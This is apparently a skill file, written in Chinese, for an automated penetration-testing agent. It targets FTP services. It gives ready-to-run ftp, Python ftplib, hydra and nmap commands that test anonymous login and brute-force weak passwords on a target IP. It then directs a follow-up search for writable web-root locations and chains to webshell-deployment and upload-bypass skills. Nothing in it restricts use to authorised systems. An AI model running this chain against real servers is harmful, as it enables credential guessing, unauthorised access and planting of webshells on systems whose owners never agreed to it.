---
name: ftp_anonymous_or_brute
description: 在nmap发现目标21端口开放且服务为FTP后，检测匿名登录并进行弱口令爆破
---

# FTP 匿名登录/弱口令检测

## 功能

检测FTP服务是否允许匿名登录，或使用字典爆破FTP弱口令。

## 平台兼容性

| 平台 | 兼容性 | 工具 |
|------|--------|------|
| Linux | ✅ 原生支持 | hydra, ftp, nmap |
| Windows | ✅ 支持 | hydra(WSL), ftp.exe |
| macOS | ✅ 原生支持 | hydra |

## 漏洞信息

- **漏洞类型**: 匿名访问/弱口令
- **默认匿名账号**: `anonymous` / `ftp` (密码任意)
- **常见账号**: `admin`, `ftp`, `user`, `test`

## 前置条件

- 目标 21 端口开放
- 服务识别为 FTP

## 使用步骤

### 步骤 1: 匿名登录检测

```bash
# 使用ftp命令
ftp -n {target_ip} <<EOF
user anonymous anonymous@test.com
ls
bye
EOF
```

或使用 Python：

```python
from ftplib import FTP

try:
    ftp = FTP('{target_ip}', timeout=10)
    ftp.login('anonymous', 'anonymous@test.com')
    print(f'匿名登录成功! 目录列表: {ftp.nlst()}')
    ftp.quit()
except Exception as e:
    print(f'匿名登录失败: {e}')
```

### 步骤 2: 弱口令爆破

```bash
# Hydra爆破
hydra -L users.txt -P passwords.txt ftp://{target_ip}

# 针对常见FTP账号
hydra -l admin -P top1000.txt ftp://{target_ip}
```

### 步骤 3: Nmap脚本检测

```bash
nmap -p21 --script ftp-anon,ftp-brute {target_ip}
```

## 成功标志

- 匿名登录成功（FTP 230 响应）
- Hydra 输出 `[21][ftp] host: ... login: ... password: ...`

## 验证成功后动作

1. 连接到FTP并列出文件
2. 检查敏感文件上传/下载权限
3. 查找Web根目录中可上传webshell的位置

## 关联 Skill

- `nmap_fast`: 发现21端口
- `webshell_deploy`: 如有写权限可上传webshell
- `file_upload_bypass`: FTP上传配合Web目录利用
